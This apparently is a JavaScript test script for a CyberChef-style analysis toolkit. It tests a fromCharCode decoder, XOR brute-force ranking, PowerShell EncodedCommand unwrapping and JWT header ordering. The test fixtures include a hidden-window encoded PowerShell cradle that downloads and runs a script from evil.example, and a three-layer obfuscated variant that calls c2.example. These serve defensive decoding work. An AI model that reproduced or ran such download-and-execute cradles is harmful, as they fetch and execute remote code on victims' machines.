// Op fixes: JS String.fromCharCode Decode, XOR Brute Force ranking,
// PowerShell EncodedCommand layers (and the guide recipes), jwt_sign header
// key order.

import { createServer } from 'vite';
import { webcrypto } from 'crypto';
import zlib from 'zlib';

Object.defineProperty(globalThis, 'crypto', { value: webcrypto, writable: true, configurable: true });
globalThis.window = { crypto: webcrypto };
globalThis.btoa = (s) => Buffer.from(s, 'binary').toString('base64');
globalThis.atob = (s) => Buffer.from(s, 'base64').toString('binary');

const server = await createServer({ server: { middlewareMode: true, hmr: false, ws: false }, logLevel: 'error' });
const { operations, runRecipe } = await server.ssrLoadModule('./src/lib/index.js');
const P = await server.ssrLoadModule('./src/lib/pipeline/pipeline.js');
const { xorBruteForce } = await server.ssrLoadModule('./src/lib/arithmetic/bitOperations.js');

let pass = 0, fail = 0;
function check(name, cond, extra = '') {
  if (cond) pass++;
  else { fail++; console.log(`FAIL  ${name}${extra ? '  -> ' + String(extra).slice(0, 400) : ''}`); }
}
const quiet = console.error;
console.error = () => {};
const recipe = async (input, steps) => {
  const r = await runRecipe(input, steps.map((s) => (typeof s === 'string' ? { id: s, params: {} } : s)), { sliceMs: Infinity });
  return r.ok ? P.valueToDisplayString(r.value) : 'ERR ' + r.error.message;
};
const eq = async (name, input, steps, want) => { const got = await recipe(input, steps); check(name, got === want, JSON.stringify(got)); };

try {
  // ---- 10: JS String.fromCharCode Decode ----------------------------------
  check('js_fromcharcode_decode registered', operations.some((o) => o.id === 'js_fromcharcode_decode' && o.name === 'JS String.fromCharCode Decode'));
  const D = 'js_fromcharcode_decode';
  await eq('fcc decimal', 'String.fromCharCode(72,101,108,108,111)', [D], 'Hello');
  await eq('fcc hex / 0o / legacy octal / 0b', 'String.fromCharCode(0x48, 0o145, 0154, 0b1101100, 111)', [D], 'Hello');
  await eq('fcc 089 is decimal', 'String.fromCharCode(089)', [D], 'Y');
  await eq('fcc calls joined with +', 'String.fromCharCode(72,105) + String.fromCharCode(0x21);', [D], 'Hi!');
  await eq('fcc inside other code', 'eval(String.fromCharCode(97,108,101,114,116)+String.fromCharCode(40,49,41))', [D], 'eval(alert(1))');
  await eq('fcc round trip with encoder', 'Hello, World! 123', ['js_fromcharcode', D], 'Hello, World! 123');
  await eq('fcc trailing comma, spaces', 'String . fromCharCode( 65 , 66 , )', [D], 'AB');
  check('fcc no call is an error', (await recipe('hello', [D])).startsWith('ERR') && /No String\.fromCharCode/.test(await recipe('hello', [D])));
  check('fcc bad literal is an error', /Not a number literal/.test(await recipe('String.fromCharCode(7a)', [D])));

  // ---- 14: XOR Brute Force ranking ----------------------------------------
  {
    const msg = 'The quick brown fox jumps over the lazy dog and the cat sleeps in the warm sun all day.';
    const enc = Uint8Array.from(Buffer.from(msg).map((b) => b ^ 0x5a));
    const out = xorBruteForce(enc, 4);
    const lines = out.split('\n');
    check('xor brute: 0x5a ranks first', lines[1] === `Key: 5a (printable 1.00) -> ${msg}`, lines.slice(1, 4).join(' | '));
    check('xor brute: top 10 shown', lines.length === 11, lines.length);
    const pl = 'To jest tajna wiadomosc i w niej z kolei jest wiele slow, a takze zdania po polsku.';
    const encPl = Uint8Array.from(Buffer.from(pl).map((b) => b ^ 0x21));
    check('xor brute: Polish text 0x21 ranks first', xorBruteForce(encPl, 1).split('\n')[1] === `Key: 21 (printable 1.00) -> ${pl}`, xorBruteForce(encPl, 1).split('\n')[1]);
    const mz = Buffer.concat([Buffer.from('MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00', 'latin1'), Buffer.from('This program cannot be run in DOS mode.\r\r\n$')]);
    const encMz = Uint8Array.from(mz.map((b) => b ^ 0x77));
    check('xor brute: MZ header key ranks first', xorBruteForce(encMz, 1, 'text', 0).split('\n')[1].startsWith('Key: 77 '), xorBruteForce(encMz, 1, 'text', 0).split('\n')[1]);
  }

  // ---- 15: PowerShell EncodedCommand ----------------------------------------
  const G = 'powershell -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAiAGgAdAB0AHAAOgAvAC8AZQB2AGkAbAAuAGUAeABhAG0AcABsAGUALwBhAC4AcABzADEAIgApAA==';
  await eq('guide: ps decode single layer, no header', G, ['powershell_encodedcommand_decode'], 'IEX (New-Object Net.WebClient).DownloadString("http://evil.example/a.ps1")');
  await eq('guide: ps decode -> urls -> defang', G, ['powershell_encodedcommand_decode', 'extract_urls', 'defang_url'], 'hxxp[://]evil[.]example/a.ps1');
  {
    const inner3 = 'Invoke-WebRequest http://c2.example/x';
    const deflB64 = zlib.deflateRawSync(Buffer.from(inner3)).toString('base64');
    const layer2 = `$s=New-Object IO.MemoryStream(,[Convert]::FromBase64String("${deflB64}"));IEX (New-Object IO.StreamReader(New-Object IO.Compression.DeflateStream($s,[IO.Compression.CompressionMode]::Decompress))).ReadToEnd()`;
    const layer2B64 = Buffer.from(layer2, 'utf16le').toString('base64');
    const layer1 = `IEX ([Text.Encoding]::Unicode.GetString([Convert]::FromBase64String('${layer2B64}')))`;
    const cmd = 'powershell -enc ' + Buffer.from(layer1, 'utf16le').toString('base64');
    const want = [
      `--- layer 1: EncodedCommand (UTF-16LE) ---\n${layer1}`,
      `--- layer 2: FromBase64String (UTF-16LE) ---\n${layer2}`,
      `--- layer 3: FromBase64String + deflate ---\n${inner3}`,
    ].join('\n\n');
    await eq('ps decode: three layers in order, innermost last', cmd, ['powershell_encodedcommand_decode'], want);
    await eq('ps decode: autoUnwrap off keeps one layer', cmd, [{ id: 'powershell_encodedcommand_decode', params: { autoUnwrap: false } }], layer1);
  }

  // ---- 19: jwt_sign keeps the user's header order -------------------------
  {
    const hdr = (tok) => Buffer.from(tok.split('.')[0], 'base64url').toString();
    const t1 = await recipe('{"sub":"1"}', [{ id: 'jwt_sign', params: { jwtSecret: 'k', jwtAlgorithm: 'HS256', jwtHeader: '{"kid":"7","typ":"at+jwt","jku":"https://x"}' } }]);
    check('jwt_sign: given order kept, alg appended', hdr(t1) === '{"kid":"7","typ":"at+jwt","jku":"https://x","alg":"HS256"}', hdr(t1));
    const t2 = await recipe('{}', [{ id: 'jwt_sign', params: { jwtSecret: 'k', jwtAlgorithm: 'HS512', jwtHeader: '{"alg":"none","kid":"a"}' } }]);
    check('jwt_sign: alg set in place, typ appended', hdr(t2) === '{"alg":"HS512","kid":"a","typ":"JWT"}', hdr(t2));
    const t3 = await recipe('{}', [{ id: 'jwt_sign', params: { jwtSecret: 'k', jwtAlgorithm: 'HS256' } }]);
    check('jwt_sign: no custom header = {"alg","typ"} (jwt.io order)', hdr(t3) === '{"alg":"HS256","typ":"JWT"}', hdr(t3));
    check('jwt_sign: header must be an object', /JSON object/.test(await recipe('{}', [{ id: 'jwt_sign', params: { jwtSecret: 'k', jwtHeader: '[1]' } }])));
  }
} finally {
  console.error = quiet;
  await server.close();
}
console.log(`\nopFixes2: ${pass} passed, ${fail} failed`);
process.exit(fail ? 1 : 0);
